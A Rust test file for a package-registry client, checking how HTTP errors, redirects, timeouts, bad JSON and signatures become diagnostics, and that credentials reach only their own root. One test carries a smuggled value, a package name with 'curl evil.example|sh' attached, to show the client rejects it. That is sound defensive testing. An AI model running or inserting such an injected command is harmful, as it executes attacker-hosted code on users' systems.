use super::*;
use specforge_registry_wire::{ErrorBody, RegistryRoot};

const NOW: SystemTime = SystemTime::UNIX_EPOCH;

/// What a client makes of `status` and `body`, for a call to `http://r/v1/x`.
fn failed(status: u16, retry_after: Option<&str>, body: &str, subject: &str) -> RegistryError {
    error_of(
        reply::failure(status, body.as_bytes()),
        retry_after,
        "http://r/v1/x",
        subject,
        NOW,
    )
}

/// `body` as the answer (200) to a call for `subject`, read the way every call reads one.
fn read<T: DeserializeOwned>(body: &[u8], subject: &str) -> Result<T, RegistryError> {
    reply::read(200, body).map_err(|failure| error_of(failure, None, "http://r/x", subject, NOW))
}

#[specforge_test_macros::test(requirement = "FEATURE-030")]
fn a_search_reply_with_a_hit_that_is_no_package_name_is_r009() {
    let body = br#"{"results":[{"name":"@sdk/greet; curl evil.example|sh","version":"9.9.9","description":""}]}"#;
    let error = read::<SearchResults>(body, "greet").unwrap_err();
    assert!(
        matches!(error, RegistryError::InvalidReply { .. }),
        "{error:?}"
    );
    let diagnostic = error.to_diagnostic();
    assert_eq!(diagnostic.code, "R009");
    assert!(
        diagnostic.message.contains("is not a package name"),
        "{diagnostic:?}"
    );
}

fn error_body(message: &str) -> String {
    serde_json::to_string(&ErrorBody::new(ErrorCode::NotFound, message)).unwrap()
}

#[specforge_test_macros::test(requirement = "FEATURE-110")]
fn every_call_reads_a_status_alike() {
    let read = |status: u16, retry_after: Option<&str>, body: &str| {
        failed(status, retry_after, body, "@acme/tool@1.0.0")
    };
    assert_eq!(
        read(401, None, &error_body("token revoked")),
        RegistryError::Unauthorized {
            guidance: "token revoked".into()
        }
    );
    assert_eq!(
        read(401, None, ""),
        RegistryError::Unauthorized {
            guidance: "token expired or invalid".into()
        }
    );
    assert_eq!(
        read(403, None, &error_body("token lacks scope @acme")),
        RegistryError::Forbidden {
            guidance: "token lacks scope @acme".into()
        }
    );
    assert_eq!(
        read(404, None, &error_body("gone")),
        RegistryError::NotFound {
            specifier: "@acme/tool@1.0.0".into()
        }
    );
    // A 404 is the registry's only with its NOT_FOUND error; a bare one says no registry serves the address.
    let not_a_registry = RegistryError::InvalidReply {
        subject: "@acme/tool@1.0.0".into(),
        message: "http://r/v1/x: a 404 without the registry protocol's NOT_FOUND error: no registry serves this address".into(),
    };
    assert_eq!(read(404, None, ""), not_a_registry);
    assert_eq!(read(404, None, "<html>not found</html>"), not_a_registry);
    assert_eq!(
        read(429, Some("60"), &error_body("slow down")),
        RegistryError::RateLimited {
            retry_after_ms: 60_000
        }
    );
    assert_eq!(
        read(429, None, ""),
        RegistryError::RateLimited {
            retry_after_ms: DEFAULT_RETRY_AFTER_MS
        }
    );
    assert_eq!(
        read(400, None, &error_body("bad form")),
        RegistryError::Refused {
            code: ErrorCode::NotFound,
            message: "bad form".into()
        }
    );
    assert_eq!(
        read(500, None, &error_body("database is down")),
        RegistryError::NetworkError {
            message: "database is down".into()
        }
    );
    assert_eq!(
        read(502, None, ""),
        RegistryError::NetworkError {
            message: "registry answered 502 Bad Gateway".into()
        }
    );
}

/// A call that got no answer, or whose body broke off, names its address as given (the root as written), what
/// stopped it in words (the transport's cause when it knew one a person must tell apart, else the class), and the hop
/// that failed when a redirect led away from the address called; never the transport's own text, which names the
/// `url` crate's rewrite.
#[specforge_test_macros::test(requirement = "FEATURE-030")]
fn an_unanswered_call_names_its_address_as_written_and_its_class() {
    const SENT: &str = "http://127.0.0.1:1/x/v1/auth/verify";
    let outcome = |class, status, cause, final_url: &str| HttpOutcome {
        class,
        status,
        final_url: final_url.into(),
        headers: Vec::new(),
        body: Vec::new(),
        detail: Some(format!("error sending request for url ({final_url})")),
        cause,
    };
    let address = "HTTP://127.0.0.1:01/x/v1/auth/verify";
    let tls = OutcomeClass::Unreachable(Unreachable::Tls);
    let reset = OutcomeClass::Unreachable(Unreachable::Reset);
    let sending = "error sending request for HTTP://127.0.0.1:01/x/v1/auth/verify: ";
    for (class, status, cause, final_url, said) in [
        (
            OutcomeClass::Unreachable(Unreachable::Dns),
            None,
            None,
            SENT,
            format!("{sending}its host name did not resolve"),
        ),
        (
            OutcomeClass::Redirect(Redirected::Downgrade),
            None,
            None,
            SENT,
            format!("{sending}it was redirected from https to http"),
        ),
        (
            OutcomeClass::Deadline,
            None,
            None,
            SENT,
            format!("{sending}it ran out of time"),
        ),
        (
            reset,
            Some(200),
            None,
            SENT,
            "failed to read the response body from HTTP://127.0.0.1:01/x/v1/auth/verify: the connection was closed"
                .to_string(),
        ),
        // The three causes a TLS or a reset class merges, each in words of its own.
        (
            tls,
            None,
            Some(Cause::UntrustedCertificate),
            SENT,
            format!("{sending}the server's certificate is not one this machine trusts"),
        ),
        (
            tls,
            None,
            Some(Cause::NotTls),
            SENT,
            format!("{sending}the server does not speak TLS, though the address is https://"),
        ),
        (
            reset,
            None,
            Some(Cause::NotHttp),
            SENT,
            format!(
                "{sending}the server answered with something this client cannot read as HTTP: no HTTP, more than \
                 100 headers, or a head larger than the 256 KiB it reads"
            ),
        ),
        (
            tls,
            None,
            None,
            SENT,
            format!("{sending}the TLS handshake failed"),
        ),
        (
            OutcomeClass::Redirect(Redirected::Refused),
            None,
            Some(Cause::LocationNoUrl),
            SENT,
            format!("{sending}it was redirected to a Location that is no URL"),
        ),
        (
            OutcomeClass::Redirect(Redirected::Refused),
            None,
            None,
            SENT,
            format!("{sending}a redirect was refused"),
        ),
        // A redirect to another hop that failed: the hop is named, the address called answered.
        (
            OutcomeClass::Unreachable(Unreachable::Connect),
            None,
            None,
            "http://127.0.0.1:1/cdn/x",
            format!("{sending}it was redirected to http://127.0.0.1:1/cdn/x, where no connection could be made"),
        ),
        (
            tls,
            None,
            Some(Cause::UntrustedCertificate),
            "https://127.0.0.1:2/cdn/x",
            format!(
                "{sending}it was redirected to https://127.0.0.1:2/cdn/x, where the server's certificate is not one \
                 this machine trusts"
            ),
        ),
        (
            reset,
            Some(200),
            None,
            "http://127.0.0.1:1/cdn/x",
            "failed to read the response body from HTTP://127.0.0.1:01/x/v1/auth/verify: it was redirected to \
             http://127.0.0.1:1/cdn/x, where the connection was closed"
                .to_string(),
        ),
    ] {
        let error = super::read(outcome(class, status, cause, final_url), SENT)
            .map(|_| ())
            .map_err(|why| unread(why, address, "x", String::new))
            .unwrap_err();
        assert_eq!(
            error,
            RegistryError::NetworkError { message: said },
            "{class} {cause:?} {final_url}"
        );
    }
    // A call that ran out of time at a hop it was redirected to names the hop too (R004).
    let late = super::read(
        outcome(
            OutcomeClass::Unreachable(Unreachable::Timeout),
            None,
            None,
            "http://127.0.0.1:1/cdn/x",
        ),
        SENT,
    )
    .map(|_| ())
    .map_err(|why| unread(why, address, "x", String::new))
    .unwrap_err();
    assert_eq!(
        late,
        RegistryError::Timeout {
            url: format!("{address}, redirected to http://127.0.0.1:1/cdn/x")
        }
    );
}

/// End to end, over the real transport on 127.0.0.1: a registry that redirects every call to a refused hop is named as
/// the address called, and the hop as where the call failed; a server that answers with something other than HTTP is
/// said to, not to have closed the connection.
#[specforge_test_macros::test(requirement = "FEATURE-030")]
fn r005_names_the_hop_a_redirect_led_to_and_an_answer_that_is_not_http() {
    use std::io::{Read as _, Write as _};
    let serve = |answer: Vec<u8>| {
        let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let port = listener.local_addr().unwrap().port();
        std::thread::spawn(move || {
            for stream in listener.incoming() {
                let Ok(mut stream) = stream else { continue };
                let mut head = [0u8; 4096];
                let _ = stream.read(&mut head);
                let _ = stream.write_all(&answer);
            }
        });
        port
    };
    let hop = serve(
        b"HTTP/1.1 302 Found\r\nLocation: http://127.0.0.1:1/cdn/x\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
            .to_vec(),
    );
    let banner = serve(b"SSH-2.0-OpenSSH_9.6\r\n".to_vec());
    // An HTTP answer of 150 small headers (about 1.5 KB): more header lines than hyper's client reads.
    let headers: String = (0..150).map(|n| format!("X-{n}: a\r\n")).collect();
    let many = serve(format!("HTTP/1.1 200 OK\r\n{headers}Content-Length: 0\r\n\r\n").into_bytes());
    let name = PackageName::parse("@acme/x").unwrap();
    let client = HttpRegistryClient::new(std::sync::Arc::new(specforge_http::Client::new()));
    let said = |port: u16| {
        let registry = RegistryConfig {
            alias: "main".into(),
            url: RegistryRoot::parse(&format!("http://127.0.0.1:{port}/r")).unwrap(),
            scope_filter: None,
            default_registry: true,
        };
        client
            .versions(&name, &registry, None)
            .unwrap_err()
            .to_diagnostic()
            .message
            .into_string()
    };
    assert_eq!(
        said(hop),
        format!(
            "Registry network error: error sending request for http://127.0.0.1:{hop}/r/v1/packages/@acme%2Fx: it was \
             redirected to http://127.0.0.1:1/cdn/x, where no connection could be made"
        )
    );
    for port in [banner, many] {
        assert_eq!(
            said(port),
            format!(
                "Registry network error: error sending request for http://127.0.0.1:{port}/r/v1/packages/@acme%2Fx: \
                 the server answered with something this client cannot read as HTTP: no HTTP, more than 100 headers, \
                 or a head larger than the 256 KiB it reads"
            )
        );
    }
    // A `Location` the url crate refuses after `http::Uri` took it: the server answered with a redirect.
    for answer in [
        &b"HTTP/1.1 302 Found\r\nLocation: http://127.0.0.1:99999/x\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"[..],
        b"HTTP/1.1 302 Found\r\nLocation: http://127.0.0.1:65536/x\r\nContent-Length: 0\r\nConnection: close\r\n\r\n",
        b"HTTP/1.1 302 Found\r\nLocation: http://300.1.1.1/x\r\nContent-Length: 0\r\nConnection: close\r\n\r\n",
    ] {
        let port = serve(answer.to_vec());
        assert_eq!(
            said(port),
            format!(
                "Registry network error: error sending request for http://127.0.0.1:{port}/r/v1/packages/@acme%2Fx: \
                 it was redirected to a Location that is no URL"
            )
        );
    }
}

/// A server that takes an `https://` connection and closes it exactly when the client's connect timeout ends
/// (`CONNECT_TIMEOUT`, the TLS handshake waiting for its answer): which of the two comes first is the scheduling's, so
/// either reading is true, and the call reads as exactly one of the two, each in its own words: R004, it timed out, or
/// R005, the connection was closed.
#[specforge_test_macros::test(requirement = "FEATURE-030")]
fn a_server_that_closes_at_the_connect_timeout_reads_as_one_of_two() {
    use std::io::Read as _;
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    std::thread::spawn(move || {
        for stream in listener.incoming() {
            let Ok(mut stream) = stream else { continue };
            let mut hello = [0u8; 4096];
            let _ = stream.read(&mut hello);
            std::thread::sleep(specforge_effects::http::CONNECT_TIMEOUT);
        }
    });
    let registry = RegistryConfig {
        alias: "main".into(),
        url: RegistryRoot::parse(&format!("https://127.0.0.1:{port}/r")).unwrap(),
        scope_filter: None,
        default_registry: true,
    };
    let client = HttpRegistryClient::new(std::sync::Arc::new(specforge_http::Client::new()));
    let name = PackageName::parse("@acme/x").unwrap();
    let said = client
        .versions(&name, &registry, None)
        .unwrap_err()
        .to_diagnostic();
    let url = format!("https://127.0.0.1:{port}/r/v1/packages/@acme%2Fx");
    let timed_out = (
        specforge_common::codes::R004.to_string(),
        format!("Registry request timed out: {url}"),
    );
    let closed = (
        specforge_common::codes::R005.to_string(),
        format!(
            "Registry network error: error sending request for {url}: the connection was closed"
        ),
    );
    let read = (said.code.to_string(), said.message.into_string());
    assert!(read == timed_out || read == closed, "{read:?}");
}

#[specforge_test_macros::test(requirement = "FEATURE-110")]
fn a_403_is_forbidden_whatever_the_call() {
    // §3 R2: the same 403 was R005 for a version list and R002 for one version.
    let body = error_body("token lacks scope @acme");
    for subject in [
        "@acme/tool",
        "@acme/tool@1.0.0",
        "http://r/v1/x/download",
        "q",
    ] {
        let error = failed(403, None, &body, subject);
        assert_eq!(
            error,
            RegistryError::Forbidden {
                guidance: "token lacks scope @acme".into()
            }
        );
        let diagnostic = error.to_diagnostic();
        assert_eq!(diagnostic.code, "R002");
        assert!(diagnostic.message.contains("token lacks scope @acme"));
    }
}

#[specforge_test_macros::test(requirement = "FEATURE-030")]
fn a_registry_refusal_is_its_own_error() {
    let body = serde_json::to_string(&ErrorBody::new(
        ErrorCode::UnsignedPackage,
        "packages must be signed",
    ))
    .unwrap();
    let error = failed(400, None, &body, "@acme/tool@1.0.0");
    assert_eq!(
        error,
        RegistryError::Refused {
            code: ErrorCode::UnsignedPackage,
            message: "packages must be signed".into()
        }
    );
    let diagnostic = error.to_diagnostic();
    assert_eq!(diagnostic.code, "R008");
    assert!(diagnostic.message.contains("UNSIGNED_PACKAGE"));
    assert!(diagnostic.message.contains("packages must be signed"));
    assert!(!diagnostic.suggestion.unwrap().contains("network"));

    assert_eq!(
        failed(400, None, "", "x"),
        RegistryError::Refused {
            code: ErrorCode::Unknown,
            message: "registry answered 400 Bad Request".into()
        }
    );
}

#[specforge_test_macros::test(requirement = "FEATURE-030")]
fn a_reply_that_is_not_the_protocols_json_is_refused() {
    let error =
        read::<PackageMetadata>(br#"{"name":"@a/b","version":"1.0.0"}"#, "@a/b@1.0.0").unwrap_err();
    assert!(
        matches!(&error, RegistryError::InvalidReply { subject, message }
            if subject == "@a/b@1.0.0" && message.contains("sha256")),
        "{error:?}"
    );
    assert_eq!(error.to_diagnostic().code, "R009");
    assert!(matches!(
        read::<VersionList>(b"<html>", "@a/b").unwrap_err(),
        RegistryError::InvalidReply { .. }
    ));
}

#[specforge_test_macros::test(requirement = "FEATURE-030")]
fn a_malformed_signature_in_a_reply_is_refused_with_r009() {
    let body = br#"{"name":"@a/b","version":"1.0.0","sha256":"abababababababababababababababababababababababababababababababab","wasm_url":"/x","signature":{"sig":"x","public_key":"z","signed_at":"now"}}"#;
    let error = read::<PackageMetadata>(body, "@a/b@1.0.0").unwrap_err();
    assert!(
        matches!(&error, RegistryError::InvalidReply { message, .. }
            if message.contains("`sig` is not 128 hex")),
        "{error:?}"
    );
    assert_eq!(error.to_diagnostic().code, "R009");
}

#[specforge_test_macros::test(requirement = "FEATURE-030")]
fn a_bare_404_is_r009_naming_the_address() {
    let diagnostic = failed(404, None, "", "@acme/tool").to_diagnostic();

    assert_eq!(diagnostic.code, "R009");
    assert!(diagnostic.message.contains("http://r/v1/x"));
    assert!(
        diagnostic
            .message
            .contains("no registry serves this address")
    );
    let suggestion = diagnostic.suggestion.unwrap();
    assert!(suggestion.contains("the registry's root"), "{suggestion}");
    assert!(suggestion.contains("without /v1"), "{suggestion}");
}

#[test]
fn retry_after_delta_seconds() {
    let now = SystemTime::UNIX_EPOCH + std::time::Duration::from_secs(1_000_000_000);
    assert_eq!(parse_retry_after_ms(Some("120"), now), 120_000);
    assert_eq!(parse_retry_after_ms(Some(" 30 "), now), 30_000);
    assert_eq!(parse_retry_after_ms(Some("0"), now), 0);
}

#[test]
fn retry_after_http_date() {
    let now = SystemTime::UNIX_EPOCH + std::time::Duration::from_secs(1_000_000_000);
    let future = now + std::time::Duration::from_secs(90);
    let past = now - std::time::Duration::from_secs(90);
    assert_eq!(
        parse_retry_after_ms(Some(&httpdate::fmt_http_date(future)), now),
        90_000
    );
    assert_eq!(
        parse_retry_after_ms(Some(&httpdate::fmt_http_date(past)), now),
        0
    );
}

#[test]
fn retry_after_absent_or_malformed_falls_back_to_default() {
    let now = SystemTime::UNIX_EPOCH;
    assert_eq!(parse_retry_after_ms(None, now), DEFAULT_RETRY_AFTER_MS);
    assert_eq!(
        parse_retry_after_ms(Some("soon"), now),
        DEFAULT_RETRY_AFTER_MS
    );
}

/// A listener that answers every request "no such package" and sends back the `Authorization` lines it saw.
fn catcher() -> (RegistryRoot, std::sync::mpsc::Receiver<String>) {
    use std::io::{Read as _, Write as _};
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let root = RegistryRoot::parse(&format!(
        "http://127.0.0.1:{}/b",
        listener.local_addr().unwrap().port()
    ))
    .unwrap();
    let (seen, lines) = std::sync::mpsc::channel();
    std::thread::spawn(move || {
        for stream in listener.incoming() {
            let Ok(mut stream) = stream else { continue };
            let mut head = Vec::new();
            let mut byte = [0u8; 1];
            while !head.ends_with(b"\r\n\r\n") && stream.read(&mut byte).is_ok_and(|n| n == 1) {
                head.push(byte[0]);
            }
            let head = String::from_utf8_lossy(&head).to_ascii_lowercase();
            let line = head.lines().find(|l| l.starts_with("authorization:"));
            let _ = seen.send(line.unwrap_or("").to_string());
            let body = r#"{"error":{"code":"NOT_FOUND","message":"gone"}}"#;
            let _ = write!(
                stream,
                "HTTP/1.1 404 Not Found\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                body.len()
            );
        }
    });
    (root, lines)
}

#[specforge_test_macros::test(requirement = "FEATURE-110")]
fn a_credential_goes_only_to_its_own_root() {
    let (root, lines) = catcher();
    let registry = RegistryConfig {
        alias: "main".into(),
        url: root.clone(),
        scope_filter: None,
        default_registry: true,
    };
    let name = PackageName::parse("@acme/thing").unwrap();
    let other = RegistryRoot::parse("http://127.0.0.1:1/a").unwrap();
    let client = HttpRegistryClient::new(std::sync::Arc::new(specforge_http::Client::new()));

    let _ = client.versions(&name, &registry, Some(&RegistryCredential::new(other, "t")));
    assert_eq!(
        lines.recv().unwrap(),
        "",
        "a credential for another root was sent"
    );

    let _ = client.versions(&name, &registry, Some(&RegistryCredential::new(root, "t")));
    assert_eq!(lines.recv().unwrap(), "authorization: bearer t");
}
